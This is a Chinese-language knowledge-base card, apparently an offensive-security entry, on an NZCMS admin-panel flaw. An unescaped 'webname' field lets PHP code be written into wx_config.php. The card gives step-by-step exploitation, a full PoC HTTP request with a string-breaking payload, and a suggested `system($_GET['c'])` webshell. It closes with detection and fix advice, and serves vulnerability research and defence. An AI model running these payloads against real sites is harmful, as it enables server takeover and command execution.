---
id: web-php-rce-nzcms-wxpay-config-const-injection-webshell
title: NZCMS 后台微信支付配置写 wx_config.php：webname 未 addslashes 直接进单引号常量，闭合写入 phpinfo/webshell
type: scenario
domain: web
path: web/php/rce
technique: backend-config-const-unescaped-write-webshell
tags:
- php
- cms
- backend
- file-write
- webshell
- rce
- code-audit
- preg-replace
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V978
  verified_at: '2026-11-20T22:21:47+08:00'
  notes: 已对照原文代码与03/04截图核对：仅COMPANY常量拼接未addslashes，webname闭合单引号注入phpinfo的payload与截图一致，响应修改成功，访问/NZ/nzcms/plugin/nz_wxpay/wx_config.php显示PHP7.3.4与图04一致；已将卡内保存请求URL由Referer的u=wxpay-setting&r=...修正为截图实际POST的u=wxpay-setting-ajax-1；原文未写版本未设版本；dedup候选为其他CMS配置写马不同sink，非同链
url: /docs/web/php/rce/web-php-rce-nzcms-wxpay-config-const-injection-webshell/
draft: false
kb_aliases:
- wx_config.php 写入 shell
- 微信配置 getshell
- webname 参数注入
- FW() file_put_contents
- nzcms 配置写马
---

## 一句话结论

NZCMS 后台微信支付设置保存时，`setting()` 读取 `plugin/nz_wxpay/wx_config.php`，用 `preg_replace` 把 `APPID/MCHID/KEY/COMPANY` 常量替换为 POST 值，再经 `FW()` 的 `file_put_contents` 写回；其中 `APPID/MCHID/KEY` 做了 `addslashes`，但 `COMPANY` 直接拼接 `R('webname','P')`。提交 `webname=aaaaaaaaa';} phpinfo();?>/*` 即可闭合单引号常量并注入 PHP 代码，访问 `wx_config.php` 执行（原文实测弹出 phpinfo，PHP 7.3.4/Windows）。

## 原理

- **通用写文件函数**：`FW($filename,$data)` 先 `mkdir` 目录再 `file_put_contents($filename,$data)`，本身无过滤；只要调用点让 `$filename`/`$data` 可控就能写文件。
- **配置保存调用 FW**：`setting()` 在 POST 非空时取 `weixin = R('weixin','P')`，定位 `PLUGIN_PATH.'nz_wxpay/wx_config.php'`，读原文件内容 `$s`，逐行 `preg_replace` 替换常量：
  - `const APPID = '...'` → `addslashes($weixin['APPID'])`；
  - `const MCHID`、`const KEY` 同样 `addslashes`；
  - `const COMPANY = '\w*';` → `"const COMPANY = '".R('webname','P')."';"`，**没有 addslashes**。
- **为什么能突破字符串**：替换后的 PHP 代码形如 `const COMPANY = 'aaaaaaaaa';} phpinfo();?>/*';`。`webname` 里的单引号未被转义，直接结束字符串；`;}` 结束语句并闭合后续结构（具体上下文按文件内容），`phpinfo();` 与 `?>` 进入 PHP 代码/退出 PHP 模式，`/*` 注释掉代码末尾追加的 `';`，文件仍是合法 PHP。
- **写入与执行**：`FW($wxFile,$s)` 把带payload 的内容覆盖写回 `wx_config.php`（插件目录位于 Web 根下，原文路径 `/NZ/nzcms/plugin/nz_wxpay/wx_config.php`），访问该文件即执行 phpinfo；同理可写 `system($_GET[..])` 等 webshell。
- **利用限制**：原文明确指出两点——需要后台管理员权限；`preg_replace` 用 `\w*` 匹配原有 `COMPANY` 值，若原值为中文等非 `\w` 字符则匹配失败、不会替换写入（因此该洞“比较鸡肋”）。
- **边界**：文章只演示 phpinfo，未演示命令执行 webshell；但写入内容完全可控，等价于任意 PHP 代码写入。CMS 版本未标注。

## 触发条件

- 目标为 NZCMS（或同结构 PHP CMS），后台微信支付设置页可访问，攻击者拥有管理员会话；
- `wx_config.php` 存在于 Web 可访问的插件目录，且 `COMPANY` 常量当前值为 `\w*` 可被正则匹配；
- Web 进程对该文件有写权限；
- 后台保存接口对 `webname` 未做转义（`addslashes` 只覆盖了 weixin 数组字段）。

## 利用步骤

1. 登录后台，进入微信支付设置页，正常提交一次，抓取 `POST /NZ/admin/index.php?u=wxpay-setting-ajax-1` 请求（设置页 Referer 为 `?u=wxpay-setting&r=...`）。
2. 保持 `weixin[APPID]/MCHID/KEY/APPSECRET` 等参数合法，构造 `webname` payload：`aaaaaaaaa';} phpinfo();?>/*`。
3. 发送请求，响应 `{"err":0,"msg":"修改成功"}` 即写入成功（若返回写入失败提示，检查 `COMPANY` 原值是否可被 `\w*` 匹配）。
4. 访问 `/NZ/nzcms/plugin/nz_wxpay/wx_config.php`，确认 phpinfo 执行。
5. 替换为 `<?php system($_GET['c']);?>` 一类 payload 获取命令执行；随后清理/恢复配置文件避免业务异常。

## PoC

原文请求（表单体，URL 编码后）：

```http
POST /NZ/admin/index.php?u=wxpay-setting-ajax-1 HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<后台会话>
Content-Type: application/x-www-form-urlencoded
Content-Length: 138

weixin%5BAPPID%5D=1155&weixin%5BMCHID%5D=5555555&weixin%5BKEY%5D=11333311&weixin%5B'APPSECRET'%5D=1111&webname=aaaaaaaaa';} phpinfo();?>/*
```

写入后访问：

```text
http://<target>/NZ/nzcms/plugin/nz_wxpay/wx_config.php
```

页面输出 PHP Version 7.3.4 等信息（原文图 04）。若要 getshell，可把 `phpinfo();` 换成 `system($_GET['c']);` 等。

## 变体与关联

- **同类“后台配置写文件 getshell”**：[[web-php-rce-phpyun-backend-config-index-fwrite-webshell]]（配置值+生成路径 fwrite 到 Web 根）、[[web-php-rce-douphp-config-reinstall-file-put-contents]]（安装配置 file_put_contents）、[[web-php-rce-install-config-unescaped-dbname]]（安装参数未转义写配置）；本卡差异是“先读原配置文件、正则替换常量、再整体写回”，且只有 COMPANY 一个字段漏了 `addslashes`。
- **通用文件写 sink**：`FW()` 等价于任意 `file_put_contents` 封装，其他调用点若 filename/data 可控也可写 shell。
- **边界**：原文只验证 phpinfo；`\w*` 正则与 `COMPANY` 原值是关键前提，不同部署可能不成立。

## 检测与防御

- **检测**：监控后台配置保存请求中 `webname` 等参数包含 `'`, `;`, `?>`, `/*`, `phpinfo`, `system` 等 PHP 语法特征；文件完整性监控 `wx_config.php` 内容变化与新增 PHP 代码；Web 目录出现异常 phpinfo 访问。
- **修复**：所有写入配置文件的字段统一 `addslashes` 或 `var_export`/白名单序列化；不要用 `preg_replace` 拼接用户输入进 PHP 源码；配置文件放到 Web 根之外或禁止直接访问。
- **加固**：后台配置接口加 CSRF/权限校验与日志；文件权限最小化；WAF 拦截含 `?>`/`phpinfo` 的表单提交（仅辅助）。
